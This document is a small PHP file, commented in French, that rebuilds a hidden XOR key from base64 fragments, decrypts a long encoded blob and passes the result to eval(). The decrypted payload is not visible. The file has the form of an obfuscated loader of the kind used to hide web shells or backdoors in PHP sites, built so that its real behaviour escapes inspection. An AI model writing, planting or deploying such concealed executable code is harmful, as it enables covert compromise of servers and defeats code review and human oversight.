<?php
// Reconstruction de la clé (clé cachée en morceaux)
$key_parts = array(
    "cTNpdQ==",
    "cmdocQ==",
    "MDlyZw==",
    "OGhxYQ==",
    "cDlyZw==",
    "aHBxYQ==",
    "ZXI1Zw==",
    "aXBlYQ==",
    "b3FpaA==",
    "amdxMw==",
    "LTk0Zw==",
    "aDg=",
);

$key = '';
foreach ($key_parts as $p) {
    $key .= base64_decode($p);
}

function xor_decrypt($data, $key) {
    $out = '';
    $key_len = strlen($key);
    for ($i=0; $i < strlen($data); $i++) {
        $out .= chr(ord($data[$i]) ^ ord($key[$i % $key_len]));
    }
    return $out;
}

$encoded_data = 'TQwZHQJqYgNVSAcOSg0uDh5aF0dPHR4FAB4aBhkASxEHAU5TZ218OUtMWgQcUR5dSQMbAh8CfVgbCRBBURp9M1JHSFADBBQHXBUMLwoPDBRJTxwOFEReFlkGAVZfQwEFVVxle000eAFNBhIVGVYcRx4ZFBYWN00XBREMD0dYSRNnbVETDRlGAhlNGEEMKh0JCxQQHgQOXR8CThVBAgsJGR9PFRpFQFJ9bxxiew8dBAQFWkJXFBEBXQZAIBsUCBJZGRkJajJIUUFQSxcWHRkDBDodWwQMUEIXBhQeG0UOH1VCQxoXAEhWCGR/D2pifDpfBwlbHBgOHhkEDg0HAjEECx1OSQtoa09RSUgYAgBGREtROAdWElZJUgQODQZDFgIGQQUUDwQXAg8YV0psbw84bWR6AxQBEh0BBQlRRURcQxQpTQVbQVxSHGV7EBlSR0oNABQZSxc4Bx4SBEVVQw4MBxZODgQdAEQXGUMKAjltFTV7PmMTBwkLBVlWHEdOARQWA2wBAhogEBIWWhxHEn1vQU9RSRoPFgRaX1xrCAZbFBNOAxsCHwIfTAECShgQEgMXAg8YV0psbw84bWR6AxQBEh0BBQlRRURcQxQkVxBXQVxSHGV7EBlSR0oNABQZSxc4Bx4SBEVVQw4MBxZOAx4IDA8VX0NFSRNcZTIMPmN4eAEdH1NNGwhWSAcIFU4BKBwAWUhFCThtSVBFQR0UGB0DFRRsQldXAkgfB1oMAgFIBwVAFwIPSE9KbHpEf21lehcUCxFBDgYeRRcGFB4bOQoCGwQZT2piGFETSQcXFh0YQlwtCFYLFEFXTxsCHwNeEggBGxcBAEJaYnsUZWBqe1VYV1cTAVcfEx8cFxAbMl9XFE8RSApsehlSR0gCFBAQG0cCNh8LAgpRTh4DAgZAAlpbCQ5RA15HBRoXT0o9Mw8=';

$decoded = xor_decrypt(base64_decode($encoded_data), $key);
eval("?>" . $decoded);
?>